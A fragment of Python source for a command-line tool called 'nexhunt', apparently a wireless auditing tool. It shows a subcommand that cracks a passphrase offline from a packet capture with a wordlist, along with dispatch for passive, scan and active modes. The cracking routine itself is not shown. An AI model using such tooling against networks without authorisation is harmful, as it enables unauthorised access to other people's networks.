    """`nexhunt crack <pcap> [wordlist]` — recover a passphrase (offline)."""
    if not args:
        print("usage: nexhunt crack <pcap> [wordlist]"); return 2
    wl = args[1] if len(args) > 1 else "/usr/share/wordlists/rockyou.txt"
    key = crack(args[0], wl)
    print("\n[+] KEY: %s" % key if key else "\n[!] passphrase not in wordlist")
    return 0 if key else 1


if __name__ == "__main__":
    arg = sys.argv[1] if len(sys.argv) > 1 else ""
    if arg == "passive":
        try:
            sys.exit(cli_passive(sys.argv[2:]))
        except KeyboardInterrupt:
            sys.exit(0)   # passive_capture already stopped + atexit restores
    elif arg == "scan":
        sys.exit(cli_scan(sys.argv[2:]))
    elif arg == "active":
        try:
            sys.exit(cli_active(sys.argv[2:]))
        except KeyboardInterrupt:
            sys.exit(0)
    elif arg == "crack":
        try:
            sys.exit(cli_crack(sys.argv[2:]))
        except KeyboardInterrupt:
            sys.exit(130)
    elif arg in ("--help", "-h"):
        print(USAGE)
    elif arg in ("--version", "-V"):
        print("nexhunt %s" % VERSION)
    elif arg == "--selftest":
        selftest()
    elif arg == "--json":
        try:
            sys.exit(json_mode(sys.argv[2:]))
        except KeyboardInterrupt:
            sys.exit(130)
    else:
        try:
            main()
        except KeyboardInterrupt:
            pass  # atexit handles restore
